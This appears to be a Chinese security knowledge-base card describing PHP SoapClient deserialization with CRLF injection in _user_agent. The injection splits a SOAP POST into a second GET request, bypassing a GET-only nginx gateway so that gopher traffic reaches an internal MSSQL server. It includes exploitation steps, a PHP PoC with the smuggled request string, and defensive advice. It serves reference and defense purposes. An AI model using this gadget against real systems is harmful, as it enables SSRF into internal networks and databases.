---
id: web-php-deserialization-soapclient-useragent-crlf-request-splitting-get
title: SoapClient _user_agent CRLF 请求分裂：只能发 POST 的 SoapClient 在流中拆出第二个 GET 请求，绕过仅限 GET 的内网网关
type: scenario
domain: web
path: web/php/deserialization
technique: soapclient-user-agent-crlf-request-splitting-get
tags:
- php
- soapclient
- crlf
- request-splitting
- ssrf
- nginx
- fastcgi
- deserialization
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1376
  verified_at: '2026-12-18T19:30:28+08:00'
  notes: '已对照原文与图14/16/17/22核对：内网 nginx 仅允许 GET（if $request_method !~ ^(GET)$ return 405）且 fastcgi_pass unix socket；SoapClient 只能 POST，用 _user_agent 注入 \n\n 拆出第二个 GET 请求（官方 exploit 的 user_agent=AAAAHaha\n\nGET /miniProxy.php?gopher://db:1433/A<encoded> HTTP/1.1\nHost: localhost\n\n 与图17/22 一致）；已把 PoC 属性名由 user_agent 更正为 _user_agent（序列化属性名，图22 s:11:"_user_agent"），并同步 staging 草稿；与既有 web-php-native-class-soapclient-call-ssrf-crlf（注头伪造 XFF/Cookie）不同 sink。无比赛名，未设 affected_versions。'
url: /docs/web/php/deserialization/web-php-deserialization-soapclient-useragent-crlf-request-splitting-get/
draft: false
kb_aliases:
- SoapClient CRLF 请求分裂
- SoapClient request splitting
- SoapClient 注入 GET 请求
- user_agent 拆出第二个请求
- SoapClient 绕过只允许 GET
---

## 一句话结论

SoapClient 在非 WSDL 模式下只能发 POST；但其 `_user_agent`（构造选项 `user_agent`）不转义 CRLF，可注入 `\n\n` 并拼出完整的第二个请求行（`GET /... HTTP/1.1` + `Host: localhost` + 空行），把一次 SOAP POST 变成同一连接上的两个请求（request splitting），从而让内网只放行 GET、对 POST 返回 405 的网关（如 nginx `if ($request_method !~ ^(GET)$) { return 405; }`）为其处理那个 GET 请求。

## 原理

- `SoapClient::__construct(null, ['location'=>..., 'uri'=>..., 'user_agent'=>...])` 走非 WSDL 模式，调用任意不存在的方法触发 `__call` 后向 location 发 POST SOAP 请求；其中 `user_agent` 原样写进 `User-Agent:` 头。
- 在 `user_agent` 中写 `AAAAHaha\n\nGET /<path> HTTP/1.1\nHost: localhost\n\n`：`\n\n` 直接结束了第一个 POST 请求的头部块，后面紧跟一行合法的 GET 请求行与 Host 头并再以空行结束——同一连接的数据流被拆成两个请求。
- 原文指出这与该内网 nginx 使用 `fastcgi_pass unix:/run/php/php7.2-fpm.sock;` 的 unix socket 流式处理有关：请求被直接按 socket 流解析，后一个 GET 会被当成新的请求处理，于是绕开 `$request_method` 只能 GET 的 405 限制。
- 该技巧让"只发 POST 的 SoapClient 原语"获得任意 GET 请求能力，可用于打只接受 GET 的内网代理端点（如本文的 miniProxy），进而升到 gopher 等协议。
- 与常见的 SoapClient CRLF 伪造请求头/XFF 不同，这里目的是"拆出第二个方法不同的请求"而不是改头。

## 触发条件

- 能反序列化 / 构造 SoapClient 并控制 `user_agent`（`location`、`uri` 也可控）。
- 存在只允许 GET 的内网 HTTP 网关/服务（POST 返回 405）。
- 目标 nginx/PHP 以 unix socket 流处理（原文环境），且请求解析能容忍 `\n` 分隔并在同一连接上处理后续请求。
- 目标能访问该内网地址（SSRF 可达）。

## 利用步骤

1. 复现/确认内网受限服务：例如 nginx 对 `$request_method !~ ^(GET)$` 返回 405，且通过 fastcgi unix socket 转发。
2. 构造 SoapClient：`location`/`uri` 指向该内网 URL，`user_agent` = `AAAAHaha\n\nGET /<目标路径>?<参数> HTTP/1.1\nHost: localhost\n\n`。
3. 通过 `__call` 触发（如 POP 链里 `$za->open(...)` 调不存在的方法）。
4. SoapClient 发出 POST，注入的第二个 GET 请求在连接流中被网关处理，拿到原本被方法限制拒绝的响应。

## PoC

```php
class SoapClient {              // 序列化时与 PHP 内置类同名，此处仅展示属性
    public $uri = "http://localhost:8080/miniProxy.php";
    public $location = "http://localhost:8080/miniProxy.php";
    public $_user_agent = NULL;   // 序列化属性名必须是 _user_agent（对应 user_agent 选项）
    public function __construct() {
        global $payload;
        $this->_user_agent = "AAAAHaha\n\nGET /miniProxy.php?gopher://db:1433/A"
            . str_replace("+", "%20", urlencode($payload))
            . " HTTP/1.1\nHost: localhost\n\n";
    }
}
```

（`$payload` 为后续要发送的原始字节，本文为 MSSQL TDS 报文；`%20` 替换 urldecode 的 `+`。）

## 变体与关联

- 同库 SoapClient 原生类 SSRF 与 user_agent 注头（伪造 X-Forwarded-For/Cookie）见 `web-php-native-class-soapclient-call-ssrf-crlf`；本卡的区别是用 CRLF 做请求分裂、把 POST 客户端变成 GET 请求来绕 `$request_method` 限制，触发条件和 PoC 不同。
- 其他 CRLF 请求分裂 gadget 见 `web/generic/crlf` 下对应卡（Python urllib、Node.js 等）。
- 后续：该 GET 打到 miniProxy 后走 gopher 重定向打 MSSQL。

## 检测与防御

- 不给不可信输入构造 SoapClient 选项的机会；禁用 Soap 扩展；反序列化用白名单。
- 网关统一对 `User-Agent` 等头值做 CRLF 过滤；不要把 HTTP 方法作为唯一的访问控制手段（用认证/来源校验）。
- 服务端/上游检查请求流里一个连接上的多个请求（request splitting 检测）；nginx 配置中避免用 `if ($request_method...)` 做安全边界。
